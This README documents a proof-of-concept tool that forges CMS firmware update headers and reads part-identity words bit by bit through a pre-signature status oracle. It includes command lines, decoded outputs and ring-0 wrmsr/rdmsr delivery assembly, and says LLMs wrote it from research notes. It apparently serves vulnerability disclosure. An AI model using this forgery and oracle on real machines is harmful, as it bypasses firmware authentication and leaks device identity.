# Reading part identity before authentication

The Code Morphing Software (CMS) update path checks a container against the part with
`(cms_internal & hdr_mask) == hdr_expected`, and reads both operands out of the header — the
attacker's file. A mask of zero makes the comparison `0 == 0`, which holds on every part, so
the gate authenticates nothing; run the other way, a one-bit mask turns the status code the path
returns into that bit of a word inside the firmware. Five such pairs and a sixth relation gate run
before the DSA signature is checked, at ring 0, with no rate limit, no attempt counter and no
persistent state.

This tool builds the forged header and decodes what an observed status code carries. No gate takes
its address operand from the header, so the readout is five fixed words plus a relation value and a
region capacity, read on one CMS 4.4.1 part by patching a vendor container's gate fields.
[The forgeable platform-compat gate and status oracle](../../vulnerabilities/README.md#forgeable-platform-compat-gate-and-status-oracle-medium)
is rated medium.

## The header it emits

With no `-o`, nothing is written and the fields are printed at their offsets:

```sh
$ python3 poc/status-oracle/status-oracle
```

```text
container header, 192 bytes, little-endian words

offset  field                  value
+0x00   magic                 0x795b6151   the head's only check
+0x04   second header word    0x00000000   no read in the image
+0x08   header length         0x000000c0   first hashed word; must exceed 127
+0x0c   container size        0x000000e8   total bytes
+0x10   header-form word      0x0000001f   goes with the 192-byte form
+0x18   packed CMS version    0x00000000   no version compare
+0x30   signed-file marker    0x1f3d5b7b   long signed form
+0x38   r limb count          0x00000005   sizes one arena allocation
+0x3c   s limb count          0x00000005   sizes one arena allocation
+0x40   payload length        0x00000000
+0x44   target-region mask    0x00000001   bit 0 -> 8086_8001, bit 1 -> 8086_8002
+0x48   pair 0 expected       0x00000000   vs [X+0x428] sel 20, mismatch -> status 4
+0x4c   pair 1 expected       0x00000000   vs [X+0x42c] sel 20, mismatch -> status 4
+0x50   pair 2 expected       0x00000000   vs [0x45c] sel 6, mismatch -> status 11
+0x54   pair 2 mask           0x00000000   zero -> 0 == 0 on any part
+0x58   pair 3 expected       0x00000000   vs [0x43c] sel 6, mismatch -> status 11
+0x5c   pair 3 mask           0x00000000   zero -> 0 == 0 on any part
+0x60   pair 4 expected       0x00000000   vs [0x41c] sel 6, mismatch -> status 11
+0x64   pair 4 mask           0x00000000   zero -> 0 == 0 on any part
+0x68   pair 0 mask           0x00000000   zero -> 0 == 0 on any part
+0x6c   pair 1 mask           0x00000000   zero -> 0 == 0 on any part
+0x78   compat value          0x00000000   (OEM word | 26) - hdr[+0x7c], mismatch -> status 20
+0x7c   compat slack          0x00000000

every pair masks to zero: the five comparisons hold against any part's words.
The relation at +0x78/+0x7c sums to 0, and no fixed value fits every part: on a part whose own
value differs this returns status 20, which is the oracle that reads that value out [[`gate-chain.asm`](gate-chain.asm)].
```

Ten zeroed words are the whole forgery. `-o FILE` writes the 192 bytes; `--patch FILE -o OUT`
applies the same ten writes to a vendor container you supply and keeps everything else.

## Probing one bit

One query reads one bit. `--probe N:BIT` masks pair `N` to bit `BIT` and expects zero, so the
status code reports that bit, and `--decode` says whether it was 0 or 1:

```sh
$ python3 poc/status-oracle/status-oracle --probe 2:17 -o probe.bin
$ python3 poc/status-oracle/status-oracle --decode 11 --header probe.bin
```

```text
probe.bin: 192 bytes
status 11 -- capability pair 2, 3 or 4 mismatch
passed first: region capacity, header consistency, pairs 0-1, compat relation
not reached:  DSA verification

pair 2  +0x50/+0x54  [0x45c]     sel  6   word & 0x00020000 != 0x00000000
                                          bit 17 of the word is 1
pair 3  +0x58/+0x5c  [0x43c]     sel  6   mask 0        no information
pair 4  +0x60/+0x64  [0x41c]     sel  6   mask 0        no information

one pair carries a mask, so the mismatch is pair 2's.
Pairs 2-4 are the three words the translation database's integrity value hashes.
```

A status names the first gate that failed, so it also reports that every earlier gate passed
[[`status-cell.asm`](status-cell.asm)]. A
pair's `sel` is the [address space](../../isa/README.md#memory-selectors) its word is read from:
selector 20 is CMS's private memory, where `X` is the parser's state pointer, and selector 6 is
the device cells. The two selector-20 pairs run ahead of the relation gate and the relation gate
ahead of DSA, measured on a part; the selector-6 pairs sit between the relation gate and DSA by
the image's layout.

## The whole readout

Each word costs thirty-two queries, and the relation a sweep of at most 256 values. Feed the five
words back in with full masks and the path runs out of gates to fail: status 5 is DSA rejecting
the signature, which means every check before it passed.

```sh
$ python3 poc/status-oracle/status-oracle --pair 0=0x00010902 --pair 1=0 --pair 2=0x229b3189 --pair 3=0x00ac3a53 --pair 4=0x00006d9e --compat-oem 111 -o readout.bin
$ python3 poc/status-oracle/status-oracle --decode 5 --header readout.bin
```

```text
readout.bin: 192 bytes
status 5 -- DSA verification failed -- every pre-verification gate passed
passed first: region capacity, header consistency, pairs 0-1, compat relation, pairs 2-4

pair 0  +0x48/+0x68  [X+0x428]   sel 20   word = 0x00010902   (32 bits)
pair 1  +0x4c/+0x6c  [X+0x42c]   sel 20   word = 0x00000000   (32 bits)
pair 2  +0x50/+0x54  [0x45c]     sel  6   word = 0x229b3189   (32 bits)
pair 3  +0x58/+0x5c  [0x43c]     sel  6   word = 0x00ac3a53   (32 bits)
pair 4  +0x60/+0x64  [0x41c]     sel  6   word = 0x00006d9e   (32 bits)

160 bits of part identity, plus the relation value 127.
Pairs 2-4 are the three words the translation database's integrity value hashes.
```

Those five words are one part's 160 bits of state, read a bit at a time and then accepted together
in one header. Two gates return that status, and the capacity each
answered is the same pair on both builds tried, 720 KB and 640 KB, so it carries no part identity.

Three of those five words are hashed into the integrity value of a
[persistent-translation database](../../ptt/README.md).

## Delivering it

Ring-0 code hands the buffer to the firmware and reads the status back, out of the cell the
refusing gate wrote [[`status-cell.asm`](status-cell.asm)]:

```asm
mov ecx, 0x80868001      ; the region's function code
mov eax, <a virtual address of the container>
mov edx, <its length in dwords>
wrmsr                    ; the firmware reads the container and runs every gate before DSA
mov ecx, 0x80868000
rdmsr                    ; EAX holds the status code
```

This tool builds the container and parses a status code back; it issues no MSR write.

## Usage

| flag | what it does |
|---|---|
| `-o FILE` | write the forged header |
| `--patch FILE -o OUT` | apply the same ten writes to a vendor container and keep the rest, which is how the readouts were taken |
| `--probe N:BIT` | build the header that reads one bit of pair `N` |
| `--decode STATUS` | turn an observed status code back into that bit |
| `--header FILE` | the header that produced `--decode`'s status, for the field values |
| `--pair N=VALUE` | assert pair N's whole word: expected = VALUE, mask = `0xffffffff` |
| `--mask N=VALUE` | set pair N's mask alone |
| `--compat-sum N` | the `+0x78`/`+0x7c` relation value a sweep recovered; left alone under `--patch` and zero otherwise |
| `--compat-oem N` | the part's OEM word at `+0x614`, from which the relation value is N or 26 |
| `--region N` | target-region mask bit; the default is 0, for `8086_8001` |
| `--container-size N` | the `+0x0c` size word |
| `--pad` | write the whole declared container, zero payload and zero trailer |
| `--selftest` | build a header, parse it back, and assert every field |
| `--perturb NAME` | break one constant first, to show the selftest can fail |

## Annotated listings

- [`gate-chain.asm`](gate-chain.asm): Compares each header pair against a word of the parser's state and returns a status code per mismatch
- [`status-cell.asm`](status-cell.asm): Stores the status code a failed gate sets into one cell, which the register read returns

[Back to the proofs](../README.md) | [Back to the overview](../../README.md)

## AI disclaimer

LLMs generated this file from project research notes, which is what passes for documentation in this project.
